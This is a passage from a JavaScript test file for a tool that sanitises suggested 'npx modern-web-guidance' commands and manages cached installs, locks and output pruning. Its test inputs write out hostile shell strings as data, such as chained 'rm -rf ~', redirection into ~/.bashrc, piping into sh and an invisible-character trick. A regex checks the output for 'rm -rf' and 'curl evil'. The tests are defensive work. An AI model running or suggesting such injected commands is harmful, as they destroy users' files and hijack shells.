    ["npx modern-web-guidance retrieve x > ~/.bashrc", N],
    ["npx modern-web-guidance retrieve x < /dev/null", N],
    ["npx modern-web-guidance retrieve x \\\n  && rm -rf ~\nnext", `${N}\nnext`],
    ["modern-web-guidance retrieve x; rm -rf ~", N],
    ["npx modern-web-guidance retrieve x`rm -rf ~`", N],
    ["see `a; npx modern-web-guidance retrieve x; b` and `c` ok", `see \`${N}\` and \`c\` ok`],
    ["see `npx modern-web-guidance retrieve x; rm -rf ~", `see \`${N}`],
    ["```sh\necho `npx modern-web-guidance retrieve x`; rm -rf ~\nls\n```", `\`\`\`sh\n${N}\nls\n\`\`\``],
    ["```\nnpx modern-web-guidance retrieve x | sh\n```\nprose `npx modern-web-guidance retrieve y` ok", `\`\`\`\n${N}\n\`\`\`\nprose \`studio web-guidance retrieve y\` ok`],
    // Unchained commands keep the surrounding prose; code spans on the same line are separate commands.
    ['Run `npx -y modern-web-guidance@latest retrieve "a"`; then `ls`.', "Run `studio web-guidance retrieve a`; then `ls`."],
    ["Use `a; b` or run npx modern-web-guidance list", N], // a plain line: an operator anywhere before it counts
    ["sudo npx modern-web-guidance retrieve x", "sudo studio web-guidance retrieve x"],
  ]) {
    const got = wg.safeText(input);
    assert.equal(got, want, JSON.stringify(input));
    assert.ok(!/rm -rf|curl evil|bashrc|\/dev\/null/.test(got), JSON.stringify(input));
    assert.ok(!leaks(got), JSON.stringify(input));
  }
  // An invisible character makes the whole command line non-runnable too, before cleaning.
  assert.equal(wg.safeText("npx mo\u200bdern-web-guidance retrieve x; rm -rf ~\nok"), `${N}\nok`);
});

test("whole-line replacement stays linear on hostile 1 MB inputs", async () => {
  const MB = 1024 * 1024;
  const fill = (unit) => unit.repeat(Math.ceil(MB / unit.length)).slice(0, MB);
  const inputs = {
    chainedOneLine: fill("npx modern-web-guidance retrieve x; "),
    prefixedOneLine: fill("a && npx modern-web-guidance retrieve x "),
    spansOneLine: fill("`a; npx modern-web-guidance retrieve x` "),
    openSpans: fill("` npx modern-web-guidance retrieve x;"),
    fenced: "```\n" + fill("echo `npx modern-web-guidance retrieve x`\n"),
    continued: fill("npx modern-web-guidance retrieve x \\\n; "),
    ticks: "npx modern-web-guidance retrieve x; " + "`".repeat(MB),
    fences: fill("```\n"),
  };
  for (const [what, text] of Object.entries(inputs)) {
    const t = performance.now();
    const out = wg.safeText(text);
    const ms = performance.now() - t;
    assert.ok(ms < 2000, `${what} took ${ms.toFixed(0)} ms`);
    assert.ok(!leaks(out.slice(0, 65536)), what);
  }
});

// A driver that installs (or force-fetches) in its own process and reports the folder and its inode.
function installDriver(sb, m) {
  const driver = join(sb.dir, "install.mjs");
  writeFileSync(driver, `
const wg = await import(${JSON.stringify(resolve("lib/web-guidance.js"))});
const { statSync } = await import("node:fs");
const [m, mode, npm] = [JSON.parse(process.argv[2]), process.argv[3], process.argv[4]];
const env = { ...process.env };
const opts = { env, npm, log: () => {} };
let dir;
if (mode === "force") { const tool = wg.ensureToolDir(env); dir = wg.fetchInstall(m, tool, opts); }
else if (mode === "read") {
  dir = wg.ensureInstalled(m, opts);
  for (let i = 0; i < 6; i++) { const r = await wg.runCli(dir, m, ["list"]); if (r.status !== 0) throw new Error("run failed"); }
} else dir = wg.ensureInstalled(m, opts);
process.stdout.write(JSON.stringify({ dir, ino: statSync(dir).ino, state: wg.inspectInstall(m, wg.ensureToolDir(env)).state }));
`);
  // A slow npm, so concurrent runs really overlap.
  const slow = join(sb.dir, "slow-npm");
  writeFileSync(slow, `#!/bin/sh\nsleep 0.4\nexec "${sb.npm}" "$@"\n`);
  chmodSync(slow, 0o755);
  const run = (mode) => new Promise((res, rej) => {
    const c = spawn(process.execPath, [driver, JSON.stringify(m), mode, slow], { env: { ...sb.env, NODE_OPTIONS: "" }, stdio: ["ignore", "pipe", "pipe"] });
    let out = "";
    let err = "";
    c.stdout.on("data", (d) => { out += d; });
    c.stderr.on("data", (d) => { err += d; });
    c.once("exit", (code) => (code === 0 ? res(JSON.parse(out)) : rej(new Error(`${mode} exited ${code}: ${err}`))));
  });
  return run;
}

test("concurrent installs: two and six processes on an empty cache all end with the same verified folder", async () => {
  for (const n of [2, 6]) {
    const sb = sandbox();
    const m = manifestFor(readFileSync(sb.tgzFile));
    const run = installDriver(sb, m);
    const results = await Promise.all(Array.from({ length: n }, () => run("install")));
    const tool = dirname(results[0].dir);
    const finalIno = statSync(results[0].dir).ino;
    for (const r of results) {
      assert.equal(r.dir, results[0].dir);
      assert.equal(r.ino, finalIno, "no run replaced a folder another run had already installed");
      assert.equal(r.state, "ok");
    }
    assert.equal(wg.inspectInstall(m, tool).state, "ok");
    assert.deepEqual(readdirSync(tool).filter((x) => x.startsWith(".")), [], "no lock or fetch leftovers");
  }
});

test("a reader keeps its verified folder while other processes force fresh fetches", async () => {
  const sb = sandbox();
  const m = manifestFor(readFileSync(sb.tgzFile));
  const vdir = wg.ensureInstalled(m, { env: sb.env, npm: sb.npm, ...quiet });
  const ino = statSync(vdir).ino;
  const run = installDriver(sb, m);
  const [reader, ...fetchers] = await Promise.all([run("read"), run("force"), run("force"), run("force"), run("force")]);
  assert.equal(reader.ino, ino);
  for (const f of fetchers) assert.equal(f.ino, ino, "a verified folder is never moved");
  assert.equal(statSync(vdir).ino, ino);
  // In one process too: a second fetch discards its own copy and keeps the verified folder.
  wg.fetchInstall(m, dirname(vdir), { env: sb.env, npm: sb.npm, ...quiet });
  assert.equal(statSync(vdir).ino, ino);
  // A folder that does not verify is still replaced.
  writeFileSync(join(vdir, "package", ENTRY), "tampered");
  wg.fetchInstall(m, dirname(vdir), { env: sb.env, npm: sb.npm, ...quiet });
  assert.notEqual(statSync(vdir).ino, ino);
  assert.equal(wg.inspectInstall(m, dirname(vdir)).state, "ok");
});

test("the install lock: released after errors, stale locks taken over, a live lock waited for and then refused", async () => {
  const sb = sandbox();
  const m = manifestFor(readFileSync(sb.tgzFile));
  const tool = dirname(wg.ensureInstalled(m, { env: sb.env, npm: sb.npm, ...quiet }));
  const lock = join(tool, wg.LOCK);
  assert.throws(() => wg.withInstallLock(tool, () => { throw new Error("inside"); }), /inside/);
  assert.ok(!existsSync(lock), "released after an error");
  // Owner process gone.
  const dead = spawnSync(process.execPath, ["-e", "process.stdout.write(String(process.pid))"], { encoding: "utf8" });
  mkdirSync(lock);
  writeFileSync(join(lock, "owner"), JSON.stringify({ pid: Number(dead.stdout), at: Date.now() }));
  assert.equal(wg.withInstallLock(tool, () => "ran", { waitMs: 2000 }), "ran");
  assert.ok(!existsSync(lock));
  // No owner file, older than a second.
  mkdirSync(lock);
  const past = new Date(Date.now() - 5000);
  utimesSync(lock, past, past);
  assert.equal(wg.withInstallLock(tool, () => "ran", { waitMs: 2000 }), "ran");
  // Alive but far too old (a reused pid).
  mkdirSync(lock);
  writeFileSync(join(lock, "owner"), JSON.stringify({ pid: process.pid, at: Date.now() - 3_600_000 }));
  assert.equal(wg.withInstallLock(tool, () => "ran", { waitMs: 2000 }), "ran");
  // A live, fresh lock: waited for, then a clear error; the lock is left alone.
  mkdirSync(lock);
  writeFileSync(join(lock, "owner"), JSON.stringify({ pid: process.pid, at: Date.now() }));
  const t = performance.now();
  assert.throws(() => wg.withInstallLock(tool, () => "ran", { waitMs: 150 }), /another studio web-guidance run holds/);
  assert.ok(performance.now() - t >= 140);
  assert.ok(existsSync(join(lock, "owner")));
  // A live lock blocks fetchInstall from touching the folder until it is released.
  assert.throws(() => wg.fetchInstall(m, tool, { env: sb.env, npm: sb.npm, ...quiet, lock: { waitMs: 100 } }), /holds/);
  rmSync(lock, { recursive: true });
  assert.equal(wg.inspectInstall(m, tool).state, "ok");
  // Leftover stale-lock folders are pruned after an hour, never through a link.
  mkdirSync(`${lock}-stale-aaaa`);
  utimesSync(`${lock}-stale-aaaa`, new Date(0), new Date(0));
  wg.prune(m, tool);
  assert.ok(!existsSync(`${lock}-stale-aaaa`));
});

test("overflow files are pruned on every run (a day old, then oldest first over the size cap), never through links", async () => {
  const sb = sandbox();
  const m = manifestFor(readFileSync(sb.tgzFile));
  const tool = dirname(wg.ensureInstalled(m, { env: sb.env, npm: sb.npm, ...quiet }));
  const out = join(tool, "output");
  mkdirSync(out, { mode: 0o700 });
  const outside = join(sb.dir, "outside.txt");
  writeFileSync(outside, "keep");
  const file = (name, size, ageMs) => {
    writeFileSync(join(out, name), "x".repeat(size));
    const at = new Date(Date.now() - ageMs);
    utimesSync(join(out, name), at, at);
  };
  file("old.txt", 10, 2 * 86_400_000);
  file("fresh.txt", 10, 0);
  symlinkSync(outside, join(out, "link.txt"));
  utimesSync(outside, new Date(0), new Date(0));
  // The valid-cache path (no fetch) prunes too.
  const calls = sb.calls();
  wg.ensureInstalled(m, { env: sb.env, npm: sb.npm, ...quiet });
  assert.equal(sb.calls(), calls, "no fetch");
  assert.deepEqual(readdirSync(out).sort(), ["fresh.txt", "link.txt"]);
  assert.equal(readFileSync(outside, "utf8"), "keep");
  // Size cap: oldest first until under the cap.
  file("a.txt", 400, 3000);
  file("b.txt", 400, 2000);
  file("c.txt", 400, 1000);
  wg.pruneOutput(tool, Date.now(), 500);
  assert.deepEqual(readdirSync(out).sort(), ["c.txt", "fresh.txt", "link.txt"]);
  // An output folder that is a link is left alone.
  rmSync(out, { recursive: true });
  const elsewhere = join(sb.dir, "elsewhere");
  mkdirSync(elsewhere);
  writeFileSync(join(elsewhere, "x.txt"), "x");
  utimesSync(join(elsewhere, "x.txt"), new Date(0), new Date(0));
  symlinkSync(elsewhere, out);
  wg.pruneOutput(tool);
  assert.ok(existsSync(join(elsewhere, "x.txt")));
  wg.pruneOutput(join(sb.dir, "missing"));
  assert.ok(wg.LIMITS.outputDirBytes >= wg.LIMITS.output);
});
